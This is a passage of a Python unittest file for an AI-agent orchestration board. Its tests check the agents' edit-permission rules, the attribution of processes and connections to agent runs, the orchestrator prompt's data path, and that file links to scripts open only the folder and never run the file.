                             text=True, env=env, timeout=30)
        self.assertEqual(out.stdout.strip(), str(HERE / "policy.json"))


class AgentsOwnSettings(unittest.TestCase):
    def test_rights_files_get_a_question_and_live_data_is_never_edited(self):
        s = json.loads(agents.claude_settings())
        ask, deny = s["permissions"]["ask"], s["permissions"]["deny"]

        def form(p):
            x = p.resolve().as_posix()
            return "/" + (("/" + x[0].lower() + x[2:]) if x[1:3] == ":/" else x)
        for name in ("policy.json", "authority.md", "board-settings.json"):
            self.assertIn(f"Edit({form(HERE / name)})", ask)
        self.assertIn(f"Edit({form(config.STATE_FILE)})", deny)
        self.assertIn(f"Edit({form(config.DATA / 'runtime')}/**)", deny)
        self.assertIn(f"Edit({form(config.PENDING)}/**)", deny)
        self.assertTrue(all(r.startswith("Edit(//") for r in ask[-3:] + deny), "absolute paths start at the root")
        self.assertFalse(any("/board/" in r and r.endswith(".py)") for r in ask + deny), "the board's code stays free to edit")
        self.assertTrue(set(permissions.ASK_RULES) <= set(ask), "the secret-file questions stay")


@unittest.skipUnless(LINUX_OR_WINDOWS, "the process lookup is for Windows and Linux")
class MarksAndNumbers(unittest.TestCase):
    """A mark counts whatever the program (a browser an agent started can be driven by it); a process that hides on
    Windows is an agent; a process number from before a reboot is nobody's run."""

    def lookup(self, marked="T1", owner=4242):
        saved = {n: getattr(peers, n) for n in ("owner", "ancestry", "marked")}
        self.addCleanup(lambda: [setattr(peers, n, f) for n, f in saved.items()])
        peers.owner = lambda *a: owner
        peers.ancestry = lambda pid: [pid, pid + 1]
        peers.marked = lambda pid: marked
        return peers.agent_of(1, 2, {})

    def test_a_marked_process_is_its_runs_agent(self):
        self.assertEqual(self.lookup(), "T1")
        self.assertEqual(self.lookup(marked=""), "")

    def test_a_process_that_hides_itself(self):
        self.assertEqual(self.lookup(marked=None), peers.UNKNOWN if sys.platform == "win32" else None)
        self.assertIsNone(self.lookup(owner=peers.HIDDEN), "Linux: hidden like a browser's sandbox: as before")

    @unittest.skipUnless(sys.platform.startswith("linux"), "the connection's process is found in /proc on Linux")
    def test_a_connection_closing_meanwhile_does_not_hide_the_caller(self):
        """The caller's other threads open and close connections while the board looks (a bridge polling for another
        card's answer): a descriptor gone since the listing is passed over, and the caller is still found."""
        import socket
        srv = socket.create_server(("127.0.0.1", 0))
        cli = socket.create_connection(srv.getsockname())
        conn, _ = srv.accept()
        self.addCleanup(lambda: [s.close() for s in (conn, cli, srv)])
        mine, want = f"/proc/{os.getpid()}/fd/", f"socket:[{os.fstat(cli.fileno()).st_ino}]"
        real = os.readlink

        def readlink(p, *a, **k):
            link = real(p, *a, **k)
            if str(p).startswith(mine) and link != want:
                raise FileNotFoundError(p)               # closed by another thread since the listing
            return link
        self.addCleanup(setattr, os, "readlink", real)
        os.readlink = readlink
        self.assertEqual(peers.owner(cli.getsockname()[1], srv.getsockname()[1]), os.getpid())

    def test_a_process_number_from_before_a_reboot_is_no_run(self):
        me = peers.started(os.getpid())
        self.assertEqual(peers.run_roots({"threads": {"T1": {"run": "running", "pid": os.getpid(), "pidStarted": me}}}, {}),
                         {os.getpid(): "T1"})
        self.assertEqual(peers.run_roots({"threads": {"T2": {"run": "running", "pid": os.getpid(),
                                                             "pidStarted": (me or 0) - 1}}}, {}), {})


class RightPlaces(unittest.TestCase):
    def test_the_orchestrator_is_told_this_boards_data_folder(self):
        text = prompts.orch_prompt((HERE / "prompts" / "orchestrator-prompt.md").read_text(encoding="utf-8"))
        self.assertNotIn("{data}", text)
        self.assertIn(config.STATE_FILE.as_posix(), text)

    def test_file_links_open_off_windows_without_running_anything(self):
        d = TMP / "links"
        d.mkdir(exist_ok=True)
        for name in ("a.png", "a.sh", "a.desktop", "a.py"):
            (d / name).write_text("x", encoding="utf-8")
        real = sys.platform
        for plat, opener in (("linux", "xdg-open"), ("darwin", "open")):
            sys.platform = plat
            try:
                self.assertEqual(web.open_command(d / "a.png"), ("viewer", [opener, str(d / "a.png")]))
                for name in ("a.sh", "a.desktop", "a.py"):      # only the folder they lie in (Finder: shown in it)
                    want = ["open", "-R", str(d / name)] if plat == "darwin" else [opener, str(d)]
                    self.assertEqual(web.open_command(d / name)[1], want, name)
                app = d / "x.app"                                 # a folder that macOS would start as a program
                app.mkdir(exist_ok=True)
                self.assertEqual(web.open_command(app)[1], ["open", "-R", str(app)] if plat == "darwin" else [opener, str(app)])
            finally:
                sys.platform = real


if __name__ == "__main__":
    unittest.main()
